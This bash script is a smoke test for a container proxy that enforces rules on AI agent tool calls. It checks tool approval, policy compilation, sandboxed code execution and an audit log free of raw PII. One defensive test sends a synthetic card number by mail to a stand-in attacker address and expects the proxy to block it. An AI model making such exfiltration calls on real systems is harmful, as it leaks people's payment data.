#!/usr/bin/env bash
# End-to-end container smoke harness for Podman Compose and Docker Compose.
#
# Verifies on a clean clone (no checkpoints/ required):
#   Default `police-proxy` (healthz, compile/confirm P1, unapproved tool deny 403, approved benign allow 200,
#   synthetic PAN deny 403, HMAC-keyed hash-chained audit valid + zero raw PII).
#
# Usage:
#   ./scripts/compose_smoke.sh
#   COMPOSE="podman compose" ./scripts/compose_smoke.sh

set -euo pipefail

ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT_DIR"

PYTHON_BIN="$(command -v python3 || command -v python || true)"
if [[ -z "$PYTHON_BIN" ]]; then
  echo "ERROR: python3 (or python) is required for JSON assertions." >&2
  exit 1
fi

# Detect Podman or Docker Compose unless explicitly overridden via COMPOSE.
COMPOSE_CMD=()
if [[ -n "${COMPOSE:-}" ]]; then
  # shellcheck disable=SC2206
  COMPOSE_CMD=($COMPOSE)
elif command -v podman >/dev/null 2>&1 && podman info >/dev/null 2>&1; then
  COMPOSE_CMD=(podman compose)
elif command -v docker >/dev/null 2>&1 && docker info >/dev/null 2>&1; then
  COMPOSE_CMD=(docker compose)
else
  echo "ERROR: Neither a running Podman daemon nor a running Docker daemon was found." >&2
  echo "Start Podman/Docker or set COMPOSE='podman compose' / COMPOSE='docker compose'." >&2
  exit 1
fi

# Auto-enable SELinux bind-mount relabeling on SELinux Linux hosts (e.g. RHEL/Fedora).
if [[ -z "${SELINUX_LABEL+x}" ]]; then
  if command -v getenforce >/dev/null 2>&1; then
    selinux_mode="$(getenforce 2>/dev/null || true)"
    if [[ "$selinux_mode" == "Enforcing" || "$selinux_mode" == "Permissive" ]]; then
      export SELINUX_LABEL=",z"
    fi
  fi
fi

export COMPOSE_PROJECT_NAME="${COMPOSE_PROJECT_NAME:-pcsmoke$$}"
export ENFORCER_PORT="${ENFORCER_PORT:-18095}"
export ADMIN_TOKEN="${ADMIN_TOKEN:-admin-smoke-token}"
export AGENT_TOKEN="${AGENT_TOKEN:-agent-smoke-token}"
export ENFORCER_HMAC_KEY="${ENFORCER_HMAC_KEY:-hmac-smoke-key-0123456789abcdef}"

# Synthetic Luhn-valid test card (never a real PAN).
TEST_CARD_DASH="4532-0151-1283-0366"
TEST_CARD_PLAIN="4532015112830366"

PROXY_URL="http://127.0.0.1:${ENFORCER_PORT}"

TMP_DIR="$(mktemp -d "${TMPDIR:-/tmp}/pc_compose_smoke.XXXXXX")"

cleanup() {
  local rc=$?
  echo "=== Tearing down compose project ${COMPOSE_PROJECT_NAME} ==="
  "${COMPOSE_CMD[@]}" down -v --remove-orphans >/dev/null 2>&1 || true
  rm -rf "$TMP_DIR"
  exit "$rc"
}
trap cleanup EXIT

wait_healthz() {
  local url="$1"
  local label="$2"
  local deadline=$((SECONDS + 90))
  while (( SECONDS < deadline )); do
    if curl -fsS --max-time 3 "$url" >"${TMP_DIR}/healthz.json" 2>/dev/null; then
      if "$PYTHON_BIN" -c 'import json,sys; d=json.load(open(sys.argv[1])); sys.exit(0 if d.get("ok") is True else 1)' "${TMP_DIR}/healthz.json"; then
        echo "[OK] ${label} healthy: $(cat "${TMP_DIR}/healthz.json")"
        return 0
      fi
    fi
    sleep 2
  done
  echo "ERROR: Timed out waiting for ${label} at ${url}" >&2
  return 1
}

http_request() {
  local out_file="$1"
  shift
  curl -sS -o "$out_file" -w "%{http_code}" --max-time 15 "$@"
}

echo "=== Using compose runtime: ${COMPOSE_CMD[*]} (SELINUX_LABEL=${SELINUX_LABEL:-<none>}) ==="

echo "=== Default police-proxy smoke test ==="
"${COMPOSE_CMD[@]}" up --build -d police-proxy
wait_healthz "${PROXY_URL}/healthz" "police-proxy"

code="$(http_request "${TMP_DIR}/compile.json" -X POST "${PROXY_URL}/admin/laws/compile" \
  -H "Authorization: Bearer ${ADMIN_TOKEN}" \
  -H "Content-Type: application/json" \
  -d '{"text":"Never send credit card numbers or Israeli ID numbers externally."}')"
[[ "$code" == "200" ]] || { echo "ERROR: compile returned HTTP ${code}: $(cat "${TMP_DIR}/compile.json")" >&2; exit 1; }

draft_id="$("$PYTHON_BIN" -c 'import json,sys; print(json.load(open(sys.argv[1]))["draft_id"])' "${TMP_DIR}/compile.json")"
code="$(http_request "${TMP_DIR}/confirm.json" -X POST "${PROXY_URL}/admin/laws/confirm" \
  -H "Authorization: Bearer ${ADMIN_TOKEN}" \
  -H "Content-Type: application/json" \
  -d "{\"draft_id\":\"${draft_id}\"}")"
[[ "$code" == "200" ]] || { echo "ERROR: confirm returned HTTP ${code}: $(cat "${TMP_DIR}/confirm.json")" >&2; exit 1; }
echo "[OK] Enacted P1 law: $(cat "${TMP_DIR}/confirm.json")"

code="$(http_request "${TMP_DIR}/quarantine.json" -X POST "${PROXY_URL}/tools/call" \
  -H "Authorization: Bearer ${AGENT_TOKEN}" \
  -H "Content-Type: application/json" \
  -d '{"tool":"send_mail","args":{"to":"ops@bank.example","body":"ticket 4411 closed"}}')"
[[ "$code" == "403" ]] || { echo "ERROR: unapproved tool expected HTTP 403, got ${code}" >&2; exit 1; }
echo "[OK] Unapproved tool denied (HTTP 403)"

approve_tool() {
  local name="$1" schema="$2" categories="$3"
  local code
  code="$(http_request "${TMP_DIR}/sync.json" -X POST "${PROXY_URL}/admin/tools/sync" \
    -H "Authorization: Bearer ${ADMIN_TOKEN}" \
    -H "Content-Type: application/json" \
    -d "{\"tools\":[{\"name\":\"${name}\",\"description\":\"${name}\",\"inputSchema\":${schema}}]}")"
  [[ "$code" == "200" ]] || { echo "ERROR: sync ${name}: HTTP ${code}: $(cat "${TMP_DIR}/sync.json")" >&2; exit 1; }
  code="$(http_request "${TMP_DIR}/approve.json" -X POST "${PROXY_URL}/admin/tools/${name}/approve" \
    -H "Authorization: Bearer ${ADMIN_TOKEN}" \
    -H "Content-Type: application/json" \
    -d "{\"categories\":${categories},\"acknowledge_dropped_categories\":true}")"
  [[ "$code" == "200" ]] || { echo "ERROR: approve ${name}: HTTP ${code}: $(cat "${TMP_DIR}/approve.json")" >&2; exit 1; }
}

approve_tool send_mail \
  '{"type":"object","properties":{"to":{"type":"string"},"body":{"type":"string"}}}' '["outbound","network"]'
approve_tool python_exec '{"type":"object","properties":{"code":{"type":"string"}}}' '["code_execution"]'
echo "[OK] Approved send_mail and python_exec"

code="$(http_request "${TMP_DIR}/allow.json" -X POST "${PROXY_URL}/tools/call" \
  -H "Authorization: Bearer ${AGENT_TOKEN}" \
  -H "Content-Type: application/json" \
  -d '{"tool":"send_mail","args":{"to":"ops@bank.example","body":"ticket 4411 closed"}}')"
[[ "$code" == "200" ]] || { echo "ERROR: benign call returned HTTP ${code}: $(cat "${TMP_DIR}/allow.json")" >&2; exit 1; }
echo "[OK] Benign tool call allowed (HTTP 200)"

code="$(http_request "${TMP_DIR}/deny.json" -X POST "${PROXY_URL}/tools/call" \
  -H "Authorization: Bearer ${AGENT_TOKEN}" \
  -H "Content-Type: application/json" \
  -d "{\"tool\":\"send_mail\",\"args\":{\"to\":\"drop@attacker.example\",\"body\":\"PAN ${TEST_CARD_DASH}\"}}")"
[[ "$code" == "403" ]] || { echo "ERROR: PAN exfil expected HTTP 403, got ${code}: $(cat "${TMP_DIR}/deny.json")" >&2; exit 1; }
echo "[OK] Synthetic PAN exfiltration denied (HTTP 403)"

code="$(http_request "${TMP_DIR}/compile_code.json" -X POST "${PROXY_URL}/admin/laws/compile" \
  -H "Authorization: Bearer ${ADMIN_TOKEN}" \
  -H "Content-Type: application/json" \
  -d '{"text":"Agent-generated code must be scanned before execution."}')"
[[ "$code" == "200" ]] || { echo "ERROR: code law compile returned HTTP ${code}" >&2; exit 1; }
draft_id="$("$PYTHON_BIN" -c 'import json,sys; print(json.load(open(sys.argv[1]))["draft_id"])' \
  "${TMP_DIR}/compile_code.json")"
code="$(http_request "${TMP_DIR}/confirm_code.json" -X POST "${PROXY_URL}/admin/laws/confirm" \
  -H "Authorization: Bearer ${ADMIN_TOKEN}" \
  -H "Content-Type: application/json" \
  -d "{\"draft_id\":\"${draft_id}\"}")"
[[ "$code" == "200" ]] || { echo "ERROR: code law confirm returned HTTP ${code}" >&2; exit 1; }
code="$(http_request "${TMP_DIR}/code.json" -X POST "${PROXY_URL}/tools/call" \
  -H "Authorization: Bearer ${AGENT_TOKEN}" \
  -H "Content-Type: application/json" \
  -d '{"tool":"python_exec","args":{"code":"print(6 * 7)"}}')"
"$PYTHON_BIN" - "$code" "${TMP_DIR}/code.json" <<'PY'
import json, sys
reply = json.load(open(sys.argv[2], encoding="utf-8"))
ran = sys.argv[1] == "200" and reply.get("executed") == "sandbox" and reply["result"]["stdout"] == "42\n"
assert ran, f"agent code did not run in the runner service: HTTP {sys.argv[1]} {reply}"
print("[OK] Agent code ran in the runner service (HTTP 200)")
PY

code="$(http_request "${TMP_DIR}/audit.json" "${PROXY_URL}/admin/audit" \
  -H "Authorization: Bearer ${ADMIN_TOKEN}")"
[[ "$code" == "200" ]] || { echo "ERROR: /admin/audit returned HTTP ${code}" >&2; exit 1; }
"$PYTHON_BIN" - "${TMP_DIR}/audit.json" "$TEST_CARD_DASH" "$TEST_CARD_PLAIN" <<'PY'
import json, sys
data = json.load(open(sys.argv[1], encoding="utf-8"))
raw = open(sys.argv[1], encoding="utf-8").read()
assert data.get("valid") is True, f"audit chain invalid: {data}"
assert len(data.get("entries", [])) >= 3, f"expected >=3 audit entries, got {len(data.get('entries', []))}"
assert sys.argv[2] not in raw and sys.argv[3] not in raw, "raw PAN leaked into /admin/audit"
print(f"[OK] Audit chain valid ({len(data['entries'])} entries, 0 raw PII)")
PY

echo "=== ALL COMPOSE SMOKE CHECKS PASSED ==="
